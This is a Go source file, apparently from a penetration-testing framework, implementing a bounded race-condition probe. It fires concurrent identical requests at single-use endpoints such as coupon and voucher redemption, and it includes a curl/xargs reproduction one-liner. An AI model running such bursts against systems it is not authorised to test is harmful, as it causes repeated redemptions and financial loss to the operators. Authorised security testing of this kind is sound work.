// Package racecheck proves TOCTOU / race-condition flaws in single-use,
// state-changing HTTP operations (coupon redemption, voucher claim, one-shot
// transfer) by firing a small BOUNDED burst of identical requests concurrently
// and reading the answer out of the RESPONSES: a single-use operation that
// succeeds more than once has a read-modify-write window.
//
// This is a vulnerability probe, never a load test. The burst defaults to 4
// concurrent requests and is hard-capped at maxBurst (8); `burst` in the
// action params can lower it or raise it to that cap and no further. The
// engagement's rules_of_engagement.max_requests_per_second is enforced by the
// engine per ACTION and is not plumbed into tools, so the cap here is the
// tool's own conservative default rather than a derived one — the whole action
// sends roughly a dozen requests against one endpoint, which is why `dos` is a
// forbidden category this adapter never needs.
//
// False positives are the real risk for a burst detector, so single-use-ness is
// PROVEN, not assumed: after the burst the tool sends one more identical
// request, and a finding is emitted only when that follow-up is REFUSED. An
// endpoint that keeps answering 2xx is repeatable by design (a read, an
// idempotent PUT) and is refuted in res.Output with no finding, however many
// burst requests succeeded.
//
// The adapter CHANGES STATE on the target by design — it causes a second
// redemption — so it declares category exploit and MaxRisk high and leaves the
// decision to the Scope Guard. It adds no gate of its own and routes around
// none. Where a sibling reset/renew endpoint exists (labs and staging commonly
// expose one), it is called once before the burst so the probe starts from a
// fresh single use instead of reporting "already consumed"; `reset=off`
// disables that.
package racecheck

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/dukotah/tyto/internal/action"
	"github.com/dukotah/tyto/internal/state"
)

const (
	// defaultBurst is how many identical requests fly concurrently. Four is
	// enough to open a read-modify-write window and small enough that it is a
	// probe rather than traffic.
	defaultBurst = 4
	// maxBurst is the hard ceiling, params included.
	maxBurst = 8
	// maxCandidates bounds how many paths are probed in one action.
	maxCandidates = 6
	// bodyCap truncates quoted response bodies in evidence.
	bodyCap = 400
)

// candidatePaths are the single-use, state-changing operations worth probing
// when the planner names no path. Deliberately short: each entry costs one
// request, and only the FIRST live single-use candidate is ever bursted.
var candidatePaths = []string{
	"/coupon/redeem?code=LAUNCH50",
	"/redeem",
	"/api/coupon/redeem",
	"/api/redeem",
	"/voucher/redeem",
	"/giftcard/redeem",
}

// resetSiblings are the last-segment replacements tried to restore a consumed
// single-use operation before the burst.
var resetSiblings = []string{"reset", "renew"}

// counterRe pulls a redemption/use counter out of a JSON-ish body so a final
// state inconsistent with one redemption can be quoted.
var counterRe = regexp.MustCompile(`(?i)"(redeemed_count|redeemed|uses|used_count|count|redemptions)"\s*:\s*(\d+)`)

// Tool is the racecheck adapter.
type Tool struct{ http *http.Client }

// New returns a racecheck adapter.
func New() *Tool {
	return &Tool{http: &http.Client{Timeout: 10 * time.Second}}
}

func (t *Tool) Name() string              { return "racecheck" }
func (t *Tool) Category() action.Category { return action.CategoryExploit }
func (t *Tool) MaxRisk() action.RiskLevel { return action.RiskHigh }

type resp struct {
	status int
	body   string
	err    error
}

func (r resp) ok() bool { return r.err == nil && r.status >= 200 && r.status < 300 }

// refused reports whether the server answered but REFUSED the operation —
// the signal that the operation is single-use. 429 is excluded on purpose: a
// rate-limit answer says nothing about single-use-ness.
func (r resp) refused() bool {
	return r.err == nil && r.status >= 400 && r.status < 500 && r.status != 429 &&
		r.status != 404 && r.status != 405 && r.status != 501
}

// live reports whether the path exists at all.
func (r resp) live() bool {
	if r.err != nil {
		return false
	}
	switch r.status {
	case 404, 405, 501, 429:
		return false
	}
	return r.status < 500
}

func (t *Tool) Execute(ctx context.Context, a action.Action) (action.Result, error) {
	res := action.Result{ActionID: a.ID, Tool: t.Name(), StartedAt: time.Now().UTC()}
	base := normalizeBase(a.Target)
	burst := burstSize(a.Params["burst"])
	method := httpMethod(a.Params["method"])
	resetAllowed := !strings.EqualFold(strings.TrimSpace(a.Params["reset"]), "off")

	var notes []string
	var findings []state.Finding

	for _, cand := range candidates(a.Target, a.Params) {
		url := joinPath(base, cand)
		first := t.send(ctx, method, url, a.Cookie)
		if !first.live() {
			notes = append(notes, fmt.Sprintf("%s: not a live operation (%s)", url, first.describe()))
			continue
		}

		resetURL := ""
		if resetAllowed {
			resetURL = t.findReset(ctx, base, cand, a.Cookie)
			if resetURL != "" {
				t.send(ctx, method, resetURL, a.Cookie)
			}
		}
		if !first.ok() && resetURL == "" {
			notes = append(notes, fmt.Sprintf("%s: refuses the operation already (%s) and no reset sibling exists, so the race window cannot be probed from a fresh state",
				url, first.describe()))
			continue
		}

		results := t.burst(ctx, method, url, a.Cookie, burst)
		var okBodies []string
		successes := 0
		for _, r := range results {
			if r.ok() {
				successes++
				okBodies = append(okBodies, fmt.Sprintf("HTTP %d %s", r.status, truncate(r.body)))
			}
		}

		// Single-use-ness is proven AFTER the burst: one more identical request.
		// If it still succeeds the operation is repeatable by design and this is
		// not a race, whatever the burst did.
		verify := t.send(ctx, method, url, a.Cookie)
		switch {
		case successes == 0:
			notes = append(notes, fmt.Sprintf("%s: %d-way burst produced no successful response (%s); nothing proven",
				url, burst, results[0].describe()))
		case verify.ok():
			notes = append(notes, fmt.Sprintf("%s: repeatable by design — a request after the %d-way burst still returns HTTP %d, so %d successes are expected behaviour, not a race",
				url, burst, verify.status, successes))
		case successes == 1 && verify.refused():
			notes = append(notes, fmt.Sprintf("%s: single-use and ATOMIC — %d concurrent identical requests yielded exactly one success and the operation is now refused (HTTP %d). Refuted.",
				url, burst, verify.status))
		case !verify.refused():
			notes = append(notes, fmt.Sprintf("%s: %d/%d requests succeeded but the follow-up request did not answer conclusively (%s), so single-use-ness is unproven; not reported",
				url, successes, burst, verify.describe()))
		default:
			findings = append(findings, t.finding(a, url, method, burst, successes, okBodies, verify, resetURL))
		}
		// Only the first live candidate is bursted: this adapter changes state,
		// and probing every guess would multiply that for no detection gain.
		break
	}

	res.Findings = findings
	res.Success = true
	res.Output = fmt.Sprintf("%s: %d race condition(s) in %d-way bursts", base, len(findings), burst)
	if len(notes) > 0 {
		res.Output += "\n" + strings.Join(notes, "\n")
	}
	res.FinishedAt = time.Now().UTC()
	return res, nil
}

func (t *Tool) finding(a action.Action, url, method string, burst, successes int, okBodies []string, verify resp, resetURL string) state.Finding {
	evidence := fmt.Sprintf("%d of %d concurrent %s %s requests succeeded; the operation is refused afterwards (HTTP %d).\nSuccessful responses:\n%s",
		successes, burst, method, url, verify.status, strings.Join(okBodies, "\n"))
	counter, counterName, hasCounter := maxCounter(okBodies)
	desc := fmt.Sprintf("The single-use operation %s checks its remaining state and then changes it without holding the two together. %d of %d identical requests sent concurrently were all accepted, and a request sent afterwards is refused (HTTP %d) — the operation is single-use, and it was used %d times.",
		url, successes, burst, verify.status, successes)
	if hasCounter {
		desc += fmt.Sprintf(" The server's own %q reached %d, a final state inconsistent with one use.", counterName, counter)
	}
	repro := fmt.Sprintf("Send %d identical %s %s requests concurrently (e.g. `seq %d | xargs -P%d -I_ curl -s -o- -w '\\n%%{http_code}\\n' %q`) and count the 2xx responses; more than one means the check and the state change are not atomic.",
		burst, method, url, burst, burst, url)
	if resetURL != "" {
		repro += fmt.Sprintf(" The probe restored a fresh single use first with %s.", resetURL)
	}
	return state.Finding{
		ID:          fmt.Sprintf("RACE-%s-0", a.ID),
		Title:       "TOCTOU race: a single-use operation succeeds more than once under concurrency",
		Severity:    state.SeverityHigh,
		Target:      url,
		Description: desc,
		Evidence:    evidence,
		Repro:       repro,
		Impact:      "Anything the application rations once per user — a discount code, a voucher, a referral credit, a withdrawal, a one-shot limit — can be claimed repeatedly by sending the request in parallel, which is direct financial loss and a break in the integrity of the balance the operation guards.",
		Tool:        "racecheck",
		Validated:   true,
	}
}

// burst fires n identical requests, released together, and returns every
// response. The barrier channel is what makes them concurrent rather than
// merely fast.
func (t *Tool) burst(ctx context.Context, method, url, cookie string, n int) []resp {
	out := make([]resp, n)
	start := make(chan struct{})
	var wg sync.WaitGroup
	for i := 0; i < n; i++ {
		wg.Add(1)
		go func(i int) {
			defer wg.Done()
			<-start
			out[i] = t.send(ctx, method, url, cookie)
		}(i)
	}
	close(start)
	wg.Wait()
	return out
}

func (t *Tool) send(ctx context.Context, method, url, cookie string) resp {
	req, err := http.NewRequestWithContext(ctx, method, url, nil)
	if err != nil {
		return resp{err: err}
	}
	req.Header.Set("User-Agent", "tyto-racecheck")
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	r, err := t.http.Do(req)
	if err != nil {
		return resp{err: err}
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(r.Body, 8<<10))
	return resp{status: r.StatusCode, body: strings.TrimSpace(string(b))}
}

// findReset looks for a sibling endpoint that restores the single use, so the
// burst can start from a fresh state. It returns "" when none answers 2xx.
func (t *Tool) findReset(ctx context.Context, base, cand, cookie string) string {
	path := cand
	if i := strings.IndexAny(path, "?#"); i >= 0 {
		path = path[:i]
	}
	slash := strings.LastIndex(path, "/")
	if slash < 0 {
		return ""
	}
	for _, sib := range resetSiblings {
		u := joinPath(base, path[:slash+1]+sib)
		if t.send(ctx, http.MethodGet, u, cookie).ok() {
			return u
		}
	}
	return ""
}

// candidates is the ordered path list to probe: an explicit `path`/`paths`
// param wins, then a path already present on the target URL, then the built-in
// guesses.
func candidates(target string, params map[string]string) []string {
	var out []string
	add := func(s string) {
		s = strings.TrimSpace(s)
		if s == "" || len(out) >= maxCandidates {
			return
		}
		for _, have := range out {
			if have == s {
				return
			}
		}
		out = append(out, s)
	}
	for _, p := range strings.Split(params["paths"], ",") {
		add(p)
	}
	add(params["path"])
	if len(out) > 0 {
		return out
	}
	if p := targetPath(target); p != "" && p != "/" {
		add(p)
	}
	for _, p := range candidatePaths {
		add(p)
	}
	return out
}

// targetPath returns the path (and query) the planner already put on the
// target URL, if any.
func targetPath(target string) string {
	t := target
	if i := strings.Index(t, "://"); i >= 0 {
		t = t[i+3:]
	}
	if i := strings.IndexAny(t, "/?#"); i >= 0 {
		return t[i:]
	}
	return ""
}

// normalizeBase reduces a target to scheme://host[:port].
func normalizeBase(target string) string {
	t := strings.TrimSpace(target)
	scheme := "http://"
	if i := strings.Index(t, "://"); i >= 0 {
		scheme = t[:i+3]
		t = t[i+3:]
	} else if strings.HasSuffix(t, ":443") || strings.HasSuffix(t, ":8443") {
		scheme = "https://"
	}
	if i := strings.IndexAny(t, "/?#"); i >= 0 {
		t = t[:i]
	}
	return scheme + t
}

func joinPath(base, path string) string {
	if !strings.HasPrefix(path, "/") {
		path = "/" + path
	}
	return strings.TrimSuffix(base, "/") + path
}

// burstSize clamps the requested burst to [2, maxBurst], defaulting to
// defaultBurst. A probe that sends one request can never see a race, and one
// that sends many is traffic.
func burstSize(raw string) int {
	n, err := strconv.Atoi(strings.TrimSpace(raw))
	if err != nil || n <= 0 {
		return defaultBurst
	}
	if n < 2 {
		return 2
	}
	if n > maxBurst {
		return maxBurst
	}
	return n
}

// httpMethod allows only the two verbs a single-use operation is reached with.
func httpMethod(raw string) string {
	switch strings.ToUpper(strings.TrimSpace(raw)) {
	case http.MethodPost:
		return http.MethodPost
	default:
		return http.MethodGet
	}
}

func (r resp) describe() string {
	if r.err != nil {
		return "no response: " + r.err.Error()
	}
	return fmt.Sprintf("HTTP %d", r.status)
}

// maxCounter finds the highest use-counter the successful responses reported.
func maxCounter(bodies []string) (int, string, bool) {
	best, name, found := 0, "", false
	for _, b := range bodies {
		for _, m := range counterRe.FindAllStringSubmatch(b, -1) {
			n, err := strconv.Atoi(m[2])
			if err != nil {
				continue
			}
			if !found || n > best {
				best, name, found = n, m[1], true
			}
		}
	}
	return best, name, found
}

func truncate(s string) string {
	s = strings.Join(strings.Fields(s), " ")
	if len(s) <= bodyCap {
		return s
	}
	return s[:bodyCap] + "…(truncated)"
}
